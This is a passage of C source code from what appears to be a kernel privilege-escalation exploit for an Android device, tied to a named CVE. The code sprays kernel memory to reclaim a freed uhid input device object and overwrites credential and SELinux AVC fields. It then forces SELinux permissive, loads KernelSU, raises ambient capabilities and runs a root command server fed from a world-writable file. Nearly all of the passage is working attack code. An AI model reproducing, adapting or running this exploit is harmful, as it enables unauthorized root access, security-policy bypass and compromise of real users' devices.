    touch_ptr = touch_cands[1];
    printf("[*] direct_uaf: touch input_dev=%#llx cpu=%d candidates=3\n",
           touch_ptr, touch_cpu);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    if (sched_getaffinity(0, sizeof(saved_aff), &saved_aff) < 0) {
        perror("sched_getaffinity");
        goto out;
    }
    /* Second trace window: start it before the free so no tracefs setup
     * window sits between uhid_destroy() and the spray.  Each spray chunk
     * is drained while tracing is live: the 1410 KB per-CPU ring would
     * otherwise wrap during a 16384-write run and overwrite the reclaim
     * record. */
    trace_reset();
    sleep_ms_exact(1);
    {
        char path[128];

        snprintf(path, sizeof(path),
                 TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", touch_cpu);
        trace_fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (trace_fd < 0) {
            fprintf(stderr, "[-] direct_uaf: spray trace open failed "
                    "errno=%d\n", errno);
            goto out;
        }
    }
    if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
        fprintf(stderr, "[-] direct_uaf: spray trace on failed\n");
        goto out;
    }
    trace_active = 1;
    sleep_ms_exact(1);
    /* Drain previous skbs and free the target on the verified allocation
     * CPU, then restore the caller's mask before spraying. */
    pinned = 1;
    if (pin_cpu_exact(touch_cpu, "uaf") != 0) {
        fprintf(stderr, "[-] direct_uaf: cannot pin capture cpu%d\n",
                touch_cpu);
        goto out;
    }
    spray_drain();
    uhid_destroy(fd_t);
    if (sched_setaffinity(0, sizeof(saved_aff), &saved_aff) != 0) {
        perror("sched_setaffinity");
        goto out;
    }
    pinned = 0;
    {
        int matched = 0;

        g_spray_pid_n = g_spray_ptr_n = g_spray_req_n = g_spray_site_n = 0;
        g_spray_bytes = 0;
        g_spray_site_sample = 0;
        g_spray_site_low_sample = 0;
        g_spray_ptr_req_sample = 0;
        g_spray_ptr_site_sample = 0;
        g_spray_ptr_low_sample = 0;
        if (avc_spray_spread_verified(trace_fd, (int)getpid(), touch_ptr,
                                      spray_n, spread_ms, spray_buf,
                                      tb, TRACE_BUF_BYTES, &matched) < 0)
            goto out;
        sleep_ms_exact(1);
        if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
            fprintf(stderr, "[-] direct_uaf: spray trace off failed\n");
            goto out;
        }
        trace_active = 0;
        sleep_ms_exact(1);
        if (!matched &&
            trace_spray_scan_fd(trace_fd, tb, TRACE_BUF_BYTES,
                                (int)getpid(), touch_ptr))
            matched = 1;
        if (!matched) {
            fprintf(stderr,
                    "[-] direct_uaf: reclaim unverified ptr=%#llx cpu=%d "
                    "bytes=%llu pidn=%ld ptrn=%ld preq=%llu psite=%#llx "
                    "plow=%#lx reqn=%ld siten=%ld site=%#llx low=%#lx\n",
                    touch_ptr, touch_cpu, g_spray_bytes,
                    g_spray_pid_n, g_spray_ptr_n, g_spray_ptr_req_sample,
                    g_spray_ptr_site_sample, g_spray_ptr_low_sample,
                    g_spray_req_n, g_spray_site_n, g_spray_site_sample,
                    g_spray_site_low_sample);
            goto out;
        }
    }
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        if (uhid_input_raw(fd_p, rep, sizeof(rep)) < 0)
            goto out;
        g_uaf_trigger_ts_ms = now_ms();
    }
    /* diting 5.10.246 uhid_char_write calls hid_input_report()
     * synchronously (vmlinux disassembly), so the vals[] store has landed
     * before write() returns.  Keep one short sesame-style guard instead
     * of the old fixed 150 ms sleep before teardown. */
    sleep_ms_exact(UAF_TRIGGER_GUARD_MS);
    rc = 0;
out:
    if (trace_active)
        (void)trace_wr(TR_PATH "/tracing_on", "0");
    if (trace_fd >= 0)
        close(trace_fd);
    if (pinned)
        (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(tb);
    free(spray_buf);
    return rc;
}

static int avc_direct_uaf_write(unsigned long long target, long spray_n,
                                long spread_ms) {
    return avc_direct_uaf_write_verified_ex(target, spray_n, spread_ms, 0);
}

/* SYN zero word (fsuid/fsgid or AVC candidate key invalidation). */
static int avc_direct_uaf_write_syn(unsigned long long target, long spray_n,
                                    long spread_ms) {
    return avc_direct_uaf_write_verified_ex(target, spray_n, spread_ms, 1);
}


static void unlink_warn(const char *path) {
    if (unlink(path) != 0 && errno != ENOENT)
        fprintf(stderr, "[-] unlink %s errno=%d\n", path, errno);
}

/* --- wait-mode child -------------------------------------------------- */

#define CHILD_HELLO 0x9941cce1U

/*
 * The parent leaves ksu.cfg in the run directory with "inline <slide> <syms>"
 * before releasing the child.  Everything after the credential patch
 * talks through files, so the log is redirected to ksu.out.
 * The permissive window was opened by the parent's AVC grant; the loader
 * only has to cover finit_module and then restore Enforcing.
 */
static void ksu_child_stage(void) {
    char cb[1024], mode[16] = "", syms[512] = "", ksm[16] = "";
    unsigned long long slide = 0;
    int cf = open(g_cve99491_ksu_cfg, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    int n, rc, consumed = 0;

    if (cf < 0)
        return;
    n = (int)read(cf, cb, sizeof(cb) - 1);
    close(cf);
    if (unlink(g_cve99491_ksu_cfg) != 0 && errno != ENOENT)
        fprintf(stderr, "[-] child: unlink ksu.cfg errno=%d\n",
                errno);
    if (n <= 0)
        return;
    cb[n] = 0;
    if (sscanf(cb, "%15s %llx %511s %15s %n", mode, &slide, syms, ksm,
               &consumed) < 2)
        return;
    if (consumed > 0) {
        while (cb[consumed] == ' ' || cb[consumed] == '\t' ||
               cb[consumed] == '\n' || cb[consumed] == '\r')
            consumed++;
        if (cb[consumed] != 0)
            return;
    }
    if (!ksm[0])
        snprintf(ksm, sizeof ksm, "finit_module");
    if (strcmp(ksm, "late-load") != 0 && strcmp(ksm, "finit_module") != 0)
        return;
    setenv("KSUD_MODE", ksm, 1);
    if (!syms[0])
        return;
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("KSU mode=%s slide=%#llx\n", mode, slide);
    (void)fsync(1);
    rc = ksu_boot_inline(slide, syms);
    printf("KSU_DONE rc=%d\n", rc);
}


/* --- diting temp-root command server -------------------------------- */
#include <stdarg.h>
#include <sys/prctl.h>
#include <sys/syscall.h>

#ifndef SYS_capget
#define SYS_capget 90
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif


/* Diagnostics survive the parent's proof-file cleanup. */
static int rs_log_fd = -1;

static void rs_log(const char *fmt, ...) {
    char b[256];
    va_list ap;
    int n;

    if (rs_log_fd < 0)
        return;
    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0) {
        size_t len = (size_t)n;

        if (len >= sizeof(b))
            len = sizeof(b) - 1;
        (void)!write(rs_log_fd, b, len);
    }
}

/* run.sh pre-creates the command/proof files world-writable.  Opening an
 * existing file does not need directory write, which this process lacks
 * (fsuid/fsgid 0 fall into the "other" class of a 0771 directory).  Keep the
 * O_CREAT fallback for the standalone `exp rootserver` test.  O_NOFOLLOW
 * rejects a symlink planted in the private run directory. */
static int rs_open_write(const char *path) {
    int f = open(path, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC);
    struct stat st;

    if (f < 0 && errno != ELOOP)
        f = open(path, O_CREAT | O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC,
                 0666);
    if (f < 0)
        return f;
    if (fstat(f, &st) != 0 || !S_ISREG(st.st_mode)) {
        close(f);
        return -1;
    }
    (void)fchmod(f, 0666);
    return f;
}

static void rs_clear_cmd(int fd) {
    if (fd >= 0 && ftruncate(fd, 0) == 0)
        return;
    {
        int f = open(g_cve99491_rs_cmd, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC);

        if (f >= 0)
            close(f);
    }
}

/* capget/capset ABI (Linux _LINUX_CAPABILITY_VERSION_3). */
struct rs_cap_hdr {
    uint32_t version;
    int pid;
};

struct rs_cap_data {
    uint32_t effective;
    uint32_t permitted;
    uint32_t inheritable;
};

/* The kernel patches this process's cred to CapEff=CapPrm=
 * 0x0005000e0005000e with CapBnd=0xe.  No exec happens between that patch
 * and the server, so the server keeps the full effective set.  Exec'd
 * commands are limited by the bounding set, so move the bounding-set DAC
 * caps into inheritable and raise them as ambient: ambient survives exec of
 * an unprivileged file.  capset() allows inheritable to grow from the
 * permitted set (no CAP_SETPCAP needed here); ambient raise then only needs
 * permitted + inheritable.  Report exactly what the kernel accepted. */
static void rs_caps_init(void) {
    struct rs_cap_hdr h;
    struct rs_cap_data d[2];
    unsigned long long eff, prm, inh, bnd = 0, amb = 0;
    int err = 0;

    memset(d, 0, sizeof(d));
    h.version = 0x20080522u;    /* _LINUX_CAPABILITY_VERSION_3 */
    h.pid = 0;
    if (syscall(SYS_capget, &h, d) != 0) {
        printf("CAPS_PREP capget errno=%d\n", errno);
        rs_log("caps capget errno=%d\n", errno);
        return;
    }
    eff = ((unsigned long long)d[1].effective << 32) | d[0].effective;
    prm = ((unsigned long long)d[1].permitted << 32) | d[0].permitted;
    inh = ((unsigned long long)d[1].inheritable << 32) | d[0].inheritable;
    {
        int sf = open("/proc/self/status", O_RDONLY);

        if (sf >= 0) {
            char sb[4096];
            int sl = (int)read(sf, sb, sizeof(sb) - 1);

            close(sf);
            if (sl > 0) {
                char *p;

                sb[sl] = 0;
                p = strstr(sb, "CapBnd:");
                if (p)
                    bnd = strtoull(p + 7, NULL, 16);
            }
        }
    }
    inh |= prm & bnd;
    d[0].effective = (uint32_t)eff;
    d[1].effective = (uint32_t)(eff >> 32);
    d[0].permitted = (uint32_t)prm;
    d[1].permitted = (uint32_t)(prm >> 32);
    d[0].inheritable = (uint32_t)inh;
    d[1].inheritable = (uint32_t)(inh >> 32);
    if (syscall(SYS_capset, &h, d) != 0)
        err = errno;
    for (int c = 0; c < 64; c++) {
        if (!((bnd >> c) & 1) || !((prm >> c) & 1))
            continue;
        if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0) != 0)
            err = errno;
        else
            amb |= 1ULL << c;
    }
    printf("CAPS_PREP eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx "
           "errno=%d\n", eff, prm, inh, bnd, amb, err);
    rs_log("caps eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx "
           "errno=%d\n", eff, prm, inh, bnd, amb, err);
    fflush(stdout);
}

static void rs_proof(const char *tag) {
    char ctx[128] = "?";
    char caps[512] = "";
    int enf = -1;
    int cf = open("/proc/self/attr/current", O_RDONLY);

    if (cf >= 0) {
        int n = (int)read(cf, ctx, sizeof(ctx) - 1);

        close(cf);
        if (n > 0) {
            while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                n--;
            ctx[n] = 0;
        }
    }
    {
        int sf = open("/proc/self/status", O_RDONLY);

        if (sf >= 0) {
            char sb[4096];
            int sl = (int)read(sf, sb, sizeof(sb) - 1);

            close(sf);
            if (sl > 0) {
                static const char *keys[] = {
                    "Uid:", "Gid:", "CapInh:", "CapPrm:", "CapEff:",
                    "CapBnd:", "CapAmb:"
                };
                size_t cl = 0;

                sb[sl] = 0;
                for (size_t k = 0; k < sizeof(keys) / sizeof(keys[0]); k++) {
                    char *p = strstr(sb, keys[k]);
                    if (!p)
                        continue;
                    char *e = strchr(p, '\n');
                    int len = e ? (int)(e - p) : (int)strlen(p);

                    if (cl + (size_t)len + 2 < sizeof(caps)) {
                        memcpy(caps + cl, p, (size_t)len);
                        cl += (size_t)len;
                        caps[cl++] = '\n';
                        caps[cl] = 0;
                    }
                }
            }
        }
    }
    {
        int ef = open("/sys/fs/selinux/enforce", O_RDONLY);

        if (ef >= 0) {
            char b[8] = "";
            int n = (int)read(ef, b, sizeof(b) - 1);

            close(ef);
            if (n > 0)
                enf = atoi(b);
        }
    }
    printf("%s uid=%u euid=%u gid=%u pid=%d enforce=%d\nctx=%s\n%s",
           tag, (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
           (int)getpid(), enf, ctx, caps);
    fflush(stdout);
}

static void rs_exec(char *line) {
    char *argv[32];
    int ac = 0;
    char *p = line;

    /* Split in place, honouring single/double quotes so callers can send
     * e.g. grep -E "Cap(Inh|Prm|Eff|Bnd)" /proc/self/status.  No escape
     * processing; a quote only groups (and is removed). */
    while (*p && ac < 31) {
        char *w, *r;
        int q = 0;

        while (*p == ' ' || *p == '\t')
            p++;
        if (!*p)
            break;
        argv[ac++] = p;
        w = p;
        r = p;
        while (*r) {
            if (q) {
                if (*r == q)
                    q = 0;
                else
                    *w++ = *r;
                r++;
            } else if (*r == '\'' || *r == '"') {
                q = (unsigned char)*r++;
            } else if (*r == ' ' || *r == '\t') {
                break;
            } else {
                *w++ = *r++;
            }
        }
        if (*r)
            r++;
        *w = 0;
        p = r;
    }
    argv[ac] = NULL;
    if (!ac)
        return;
    rs_log("exec ac=%d argv0=%s\n", ac, argv[0]);
    printf("SRV exec %s\n", argv[0]);
    {
        /* Clear the previous status in place so the client's wait cannot
         * see a stale rc. */
        int sf0 = rs_open_write(g_cve99491_rs_status);

        if (sf0 >= 0)
            close(sf0);
    }
    {
        pid_t pid = fork();

        if (pid == 0) {
            int of = rs_open_write(g_cve99491_rs_out);
            int oe = errno;

            rs_log("exec child open out rc=%d errno=%d\n", of, oe);
            if (of >= 0) {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            {
                int nf = open("/dev/null", O_RDONLY);

                if (nf >= 0) {
                    dup2(nf, 0);
                    if (nf > 2)
                        close(nf);
                }
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execv(argv[0], argv);
            if (errno == ENOENT && !strchr(argv[0], '/')) {
                char pb[256];

                snprintf(pb, sizeof(pb), "/system/bin/%s", argv[0]);
                execv(pb, argv);
            }
            execvp(argv[0], argv);
            rs_log("exec child execv failed argv0=%s errno=%d\n",
                   argv[0], errno);
            _exit(127);
        }
        if (pid > 0) {
            int st = 0;

            waitpid(pid, &st, 0);
            rs_log("exec child pid=%d rc=%#x\n", (int)pid, st);
            printf("SRV exec rc=%#x\n", st);
            {
                int sf = rs_open_write(g_cve99491_rs_status);
                int se = errno;

                rs_log("exec open status rc=%d errno=%d\n", sf, se);
                if (sf >= 0) {
                    char b[64];
                    int n = snprintf(b, sizeof b, "rc=%d\n", st);

                    (void)!write(sf, b, (size_t)n);
                    close(sf);
                }
            }
        } else {
            int ef = errno;
            int sf;

            rs_log("exec fork failed errno=%d\n", ef);
            sf = rs_open_write(g_cve99491_rs_status);
            if (sf >= 0) {
                char b[64];
                int n = snprintf(b, sizeof b, "rc=%d errno=%d\n", -1, ef);

                (void)!write(sf, b, (size_t)n);
                close(sf);
            }
        }
    }
}

static int rootserver_main(void) {
    time_t end;
    int it = 0;
    int last_err = 0;
    int shown_err = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    /* run.sh pre-creates this 0666; the O_CREAT fallback is only for the
     * standalone `exp rootserver` test. */
    rs_log_fd = open(g_cve99491_rs_log, O_WRONLY | O_APPEND | O_NOFOLLOW |
                     O_CLOEXEC);
    if (rs_log_fd < 0 && errno != ELOOP)
        rs_log_fd = open(g_cve99491_rs_log, O_CREAT | O_WRONLY | O_APPEND |
                         O_NOFOLLOW | O_CLOEXEC, 0600);
    if (rs_log_fd >= 0)
        (void)fchmod(rs_log_fd, 0600);
    rs_log("server start pid=%d uid=%u euid=%u logfd=%d errno=%d\n",
           (int)getpid(), (unsigned)getuid(), (unsigned)geteuid(),
           rs_log_fd, errno);
    printf("SRV start pid=%d uid=%u euid=%u logfd=%d\n", (int)getpid(),
           (unsigned)getuid(), (unsigned)geteuid(), rs_log_fd);
    {
        int df = open(g_cve99491_dir, O_RDONLY | O_DIRECTORY | O_NOFOLLOW);
        int de = errno;

        rs_log("server opendir tmp rc=%d errno=%d\n", df, de);
        if (df >= 0)
            close(df);
    }
    /* Do not unlink: this process has fsuid/fsgid 0, so it falls into the
     * "other" class of the 0711 run directory and unlink() needs a
     * directory write (plus a DAC_OVERRIDE capability the shell domain does
     * not grant).  Unlink would also race a command pushed early.  Clear
     * the pre-created files in place instead. */
    {
        int f = rs_open_write(g_cve99491_rs_out);

        rs_log("server truncate out rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
        f = rs_open_write(g_cve99491_rs_status);
        rs_log("server truncate status rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
        f = rs_open_write(g_cve99491_rs_cmd);
        rs_log("server truncate cmd rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
    }
    rs_caps_init();
    rs_proof("ROOTSERVER");
    end = time(NULL) + 300;
    while (time(NULL) < end) {
        int cf = open(g_cve99491_rs_cmd, O_RDWR | O_NOFOLLOW | O_CLOEXEC);

        if (cf < 0 && errno == EACCES)
            cf = open(g_cve99491_rs_cmd, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
        if (cf >= 0) {
            char line[512];
            ssize_t n = read(cf, line, sizeof(line) - 1);
            int re = errno;

            /* The client truncates and writes in place.  Only act on a
             * complete line so a poll that catches a partial write is
             * retried instead of executing a truncated command. */
            if (n > 0 &&
                (line[n - 1] == '\n' || line[n - 1] == '\r')) {
                line[n] = 0;
                while (n > 0 &&
                       (line[n - 1] == '\n' || line[n - 1] == '\r'))
                    line[--n] = 0;
                rs_log("poll cmd n=%d line=%s\n", (int)n, line);
                printf("SRV cmd %s\n", line);
                rs_clear_cmd(cf);
                close(cf);
                cf = -1;
                if (!strcmp(line, "quit")) {
                    rs_log("server quit\n");
                    break;
                }
                rs_exec(line);
            } else {
                if (n > 0)
                    rs_log("poll partial n=%d\n", (int)n);
                close(cf);
                cf = -1;
            }
            if (cf < 0)
                last_err = 0;
            (void)re;
        } else if (errno != last_err) {
            rs_log("poll open errno=%d it=%d\n", errno, it);
            if (shown_err < 5) {
                printf("SRV poll open errno=%d it=%d\n", errno, it);
                shown_err++;
            }
            last_err = errno;
        }
        if ((++it % 50) == 0)
            rs_log("poll alive it=%d\n", it);
        usleep(100000);
    }
    rs_log("server exit it=%d\n", it);
    printf("SRV exit it=%d\n", it);
    rs_proof("ROOTSERVER_EXIT");
    return 0;
}

/* Final stage of the oracle child: run one diagnostic exec, prove the
 * in-process credential, restore Enforcing and serve root commands in this
 * same task (no exec, so the patched CapEff survives). */
static void child_final_stage(void) {
    {
        int of = open(g_cve99491_ksu_out,
                      O_CREAT | O_WRONLY | O_TRUNC |
                      O_NOFOLLOW | O_CLOEXEC, 0600);
        if (of < 0)
            fprintf(stderr, "[-] child: open ksu.out errno=%d\n",
                    errno);
        else {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
    }
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("CHILD_FINAL pid=%d uid=%u\n", (int)getpid(),
           (unsigned)getuid());
#ifndef CVE99491_NO_KSU
    ksu_child_stage();
#endif
    /* Diagnostic: fork + exec one system binary with init-owned fds;
     * record the wait status in the proof file. */
    int exec_status = -2;
    {
        pid_t p = fork();
        if (p == 0) {
            int of = open(g_cve99491_exec_out,
                          O_CREAT | O_WRONLY | O_TRUNC |
                          O_NOFOLLOW | O_CLOEXEC, 0600);
            if (of < 0) {
                fprintf(stderr, "[-] child exec: open exec.out "
                        "errno=%d\n", errno);
                _exit(112);
            }
            {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            int nf = open("/dev/null", O_RDONLY);
            if (nf >= 0) {
                dup2(nf, 0);
                if (nf > 2)
                    close(nf);
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execl("/system/bin/getenforce", "getenforce", (char *)NULL);
            _exit(111);
        }
        if (p > 0) {
            int ws = 0;
            waitpid(p, &ws, 0);
            exec_status = ws;
        }
    }
    /* In-process proof: this task now runs with the patched credential. */
    {
        int pf = open(g_cve99491_child_out,
                      O_CREAT | O_WRONLY | O_TRUNC |
                      O_NOFOLLOW | O_CLOEXEC, 0600);
        if (pf < 0)
            fprintf(stderr, "[-] child: open child.out errno=%d\n",
                    errno);
        else {
            char ctx[128] = "?";
            int cf = open("/proc/self/attr/current", O_RDONLY);
            if (cf >= 0) {
                int n = (int)read(cf, ctx, sizeof(ctx) - 1);
                close(cf);
                if (n > 0) {
                    while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                        n--;
                    ctx[n] = 0;
                }
            }
            char caps[512] = "";
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    static const char *keys[] = {
                        "CapInh:", "CapPrm:", "CapEff:", "CapBnd:"
                    };
                    size_t cl = 0;
                    for (int k = 0; k < 4; k++) {
                        char *p = strstr(sb, keys[k]);
                        if (!p)
                            continue;
                        char *e = strchr(p, '\n');
                        int len = e ? (int)(e - p) : (int)strlen(p);
                        if (cl + (size_t)len + 2 < sizeof(caps)) {
                            memcpy(caps + cl, p, (size_t)len);
                            cl += (size_t)len;
                            caps[cl++] = '\n';
                            caps[cl] = 0;
                        }
                    }
                }
            }
            char out[768];
            int on = snprintf(out, sizeof out,
                              "CHILD uid=%u euid=%u gid=%u pid=%d\n"
                              "ctx=%s\n%s"
                              "exec_status=%#x (0=ran, status<<8 =failed, "
                              "low7=signal)\n",
                              (unsigned)getuid(), (unsigned)geteuid(),
                              (unsigned)getgid(), (int)getpid(), ctx, caps,
                              (unsigned)exec_status);
            (void)!write(pf, out, (size_t)on);
            close(pf);
        }
    }
    /* Hand the shell fds opened by this (ksu) domain: inherited
     * shell-labelled fds would be denied by the fd-use check after the
     * domain move. */
    {
        int of = open(g_cve99491_sh_out,
                      O_CREAT | O_WRONLY | O_TRUNC |
                      O_NOFOLLOW | O_CLOEXEC, 0600);
        if (of < 0)
            fprintf(stderr, "[-] child: open sh.out errno=%d\n",
                    errno);
        else {
            dup2(of, 1);
            dup2(of, 2);
            if (of > 2)
                close(of);
        }
        int nf = open("/dev/null", O_RDONLY);
        if (nf >= 0) {
            dup2(nf, 0);
            if (nf > 2)
                close(nf);
        }
        for (int i = 3; i < 64; i++)
            close(i);
    }
    /* Restore Enforcing: with KSU disabled the reference's post-finit_module
     * restore never runs.  fsuid is 0 and the AVC node is permissive, so the
     * owner-DAC open and the security:setenforce check stay allowed. */
    {
        int ef = open("/sys/fs/selinux/enforce", O_WRONLY);

        if (ef < 0) {
            printf("[-] restore enforce open errno=%d\n", errno);
        } else {
            if (write(ef, "1", 1) != 1)
                printf("[-] restore enforce write errno=%d\n", errno);
            close(ef);
        }
        if (selinux_enforce_now() != 1)
            printf("[-] enforce still not 1 after restore\n");
    }
    /* Serve root commands from this very process: do not exec.  execl()
     * would recompute the capability sets against cap_bset=0xe and the
     * server would lose CapEff, so call the loop in-process instead.  This
     * task already has euid/fsuid 0 and CapEff=0x0005000e0005000e; its
     * SELinux context and open fds stay valid.  rootserver_main() only
     * returns on quit or the 300 s TTL. */
    rootserver_main();
    _exit(0);
}

static int wait_child_main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    uint32_t hello = CHILD_HELLO;
    (void)!write(4, &hello, sizeof(hello));
    for (;;) {
        char c;
        ssize_t n;
        uint32_t ids[2];

        do {
            n = read(3, &c, 1);
        } while (n < 0 && errno == EINTR);
        if (n == 0)
            _exit(2);  /* parent closed the command pipe */
        if (n < 0) {
            if (errno == EAGAIN || errno == EWOULDBLOCK) {
                usleep(10000);
                continue;
            }
            _exit(2);
        }
        ids[0] = (uint32_t)getuid();
        ids[1] = (uint32_t)getgid();
        if (c == 'X') {
            /* Wait for the flag file the parent creates after the cred
             * patch.  init may open shell_data_file, so the polling keeps
             * working across the SID move. */
            int got_flag = 0;
            for (int i = 0; i < 1200; i++) {
                int gf = open(g_cve99491_go_flag,
                              O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
                if (gf >= 0) {
                    char gb;
                    if (read(gf, &gb, 1) == 1)
                        got_flag = 1;
                    close(gf);
                    if (got_flag)
                        break;
                }
                usleep(100000);
            }
            if (!got_flag) {
                fprintf(stderr, "[-] child: go.flag timeout\n");
                _exit(4);
            }
            child_final_stage();
            _exit(3);
        } else if (c == 'E') {
            /* Userspace side channel for the direct vals path: the
             * caller writes cred+0x10, so euid reports the hit. */
            uint32_t eu = (uint32_t)geteuid();
            (void)!write(4, &eu, sizeof(eu));
        } else if (c == 'C') {
            uint64_t caps[6] = { 0, 0, 0, 0, 0, 0 };
            int sf = open("/proc/self/status", O_RDONLY);
            if (sf >= 0) {
                char sb[4096];
                int sl = (int)read(sf, sb, sizeof(sb) - 1);
                close(sf);
                if (sl > 0) {
                    sb[sl] = 0;
                    char *p = strstr(sb, "CapEff:");
                    if (p)
                        caps[0] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapBnd:");
                    if (p)
                        caps[1] = strtoull(p + 7, NULL, 16);
                    p = strstr(sb, "CapPrm:");
                    if (p)
                        caps[2] = strtoull(p + 7, NULL, 16);
                    {
                        unsigned a = 0, b = 0, d = 0, e = 0;

                        p = strstr(sb, "\nUid:");
                        if (p && sscanf(p + 1, "Uid:\t%u\t%u\t%u\t%u",
                                        &a, &b, &d, &e) == 4)
                            caps[3] = a;
                        p = strstr(sb, "\nGid:");
                        if (p && sscanf(p + 1, "Gid:\t%u\t%u\t%u\t%u",
                                        &a, &b, &d, &e) == 4) {
                            caps[4] = a;
                            caps[5] = b;
                        }
                    }
                }
            }
            (void)!write(4, caps, sizeof(caps));
        } else if (c == 'B') {
            /* Trigger the setenforce AVC check under the kmem trace and
             * report the avc_node candidates.  The enforce file is opened
             * through its owner DAC bits (fsuid 0); the write is denied
             * until the parent patches the node's flags.
             *
             * A trace window can contain more than the setenforce node:
             * the enforce chr_file open check and the tracefs writes also
             * allocate avc_nodes.  Those are prewarmed outside the window
             * (below), and every remaining candidate is reported with its
             * allocation order.  A node is reported only when the run
             * starts at enforcing=1 and the 0-write was really denied. */
            unsigned long long cand[AVC_MAX_CAND];
            int ncand = 0;
            unsigned char *tb = NULL;
            int cpu = sched_getcpu();
            int open_ok = 0, oerr = 0;
            int efd = -1;
            unsigned fsu = child_fsuid();
            int pre_enf = selinux_enforce_now();
            int post_enf = -1;
            int probe_ok = 0, probes_ready = 0, trace_active = 0;
            int nv = -1;
            unsigned long long vnode[AVC_MAX_CAND];

            memset(cand, 0, sizeof(cand));
            memset(vnode, 0, sizeof(vnode));
            if (cpu < 0)
                cpu = 0;
            /* Pin this child to the CPU it is running on for the whole
             * AVC window, so the write(efd) allocation and the trace
             * read happen on the same per-CPU ring buffer regardless
             * of the --cpu mask passed by the parent. */
            {
                cpu_set_t allowed;
                int want = cpu;
                int got = -1;
                int have_mask = sched_getaffinity(0, sizeof(allowed),
                                                  &allowed) == 0;

                if (have_mask) {
                    got = pin_cpu_preferred(want, &allowed, "avc-child");
                    if (got < 0)
                        (void)sched_setaffinity(0, sizeof(allowed), &allowed);
                }
                if (got >= 0) {
                    cpu = got;
                } else {
                    int now = sched_getcpu();

                    if (now < 0 || !have_mask || !CPU_ISSET(now, &allowed)) {
                        now = -1;
                        if (have_mask)
                            for (int c = 0; c < CPU_SETSIZE; c++)
                                if (CPU_ISSET(c, &allowed)) {
                                    now = c;
                                    break;
                                }
                    }
                    cpu = now < 0 ? 0 : now;
                    fprintf(stderr,
                            "[!] avc-child: cpu%d pin unverified; "
                            "using cpu%d\n", want, cpu);
                }
            }
            if (pre_enf == 0) {
                int rf = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (rf >= 0) {
                    (void)!write(rf, "1", 1);
                    close(rf);
                }
                pre_enf = selinux_enforce_now();
            }
            if (pre_enf != 1)
                goto b_report;
            /* Outside the trace window: warm the tracefs write decision and
             * the enforce chr_file open decision, so the window contains
             * only the security:setenforce allocation. */
            trace_wr(TR_PATH "/tracing_on", "0");
            efd = open("/sys/fs/selinux/enforce", O_WRONLY);
            if (efd < 0) {
                oerr = errno;
                post_enf = selinux_enforce_now();
                goto b_report;
            }
            open_ok = 1;
            if (prctl(PR_SET_NAME, AVC_PROBE_COMM, 0, 0, 0) != 0) {
                fprintf(stderr, "[-] avc: prctl comm failed errno=%d\n",
                        errno);
                goto b_report;
            }
            if (avc_probes_setup() != 0) {
                fprintf(stderr, "[-] avc: kprobe setup failed\n");
                goto b_report;
            }
            probes_ready = 1;
            trace_reset();
            sleep_ms_exact(1);
            if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
                fprintf(stderr, "[-] avc: tracing_on enable failed\n");
                goto b_report;
            }
            trace_active = 1;
            sleep_ms_exact(1);
            (void)!write(efd, "0", 1);
            close(efd);
            efd = -1;
            /* Tracing writes are synchronous on this kernel; use one
             * short sesame-style guard between write/off/read. */
            sleep_ms_exact(1);
            if (trace_wr(TR_PATH "/tracing_on", "0") != 0) {
                fprintf(stderr, "[-] avc: tracing_on disable failed\n");
                goto b_report;
            }
            trace_active = 0;
            sleep_ms_exact(1);
            post_enf = selinux_enforce_now();
            /* Read the text trace before trace_pipe_raw consumes the rings. */
            nv = avc_text_target_nodes(AVC_PROBE_COMM, vnode,
                                       AVC_MAX_CAND);
            if (nv < 0) {
                fprintf(stderr, "[-] avc: /trace text read failed\n");
                goto b_report;
            }
            tb = malloc(TRACE_BUF_BYTES);
            if (!tb) {
                fprintf(stderr, "[-] avc: trace buffer alloc failed\n");
                goto b_report;
            }
            {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                if (tn <= 0) {
                    fprintf(stderr, "[-] avc: raw trace read failed\n");
                } else if (post_enf == 1) {
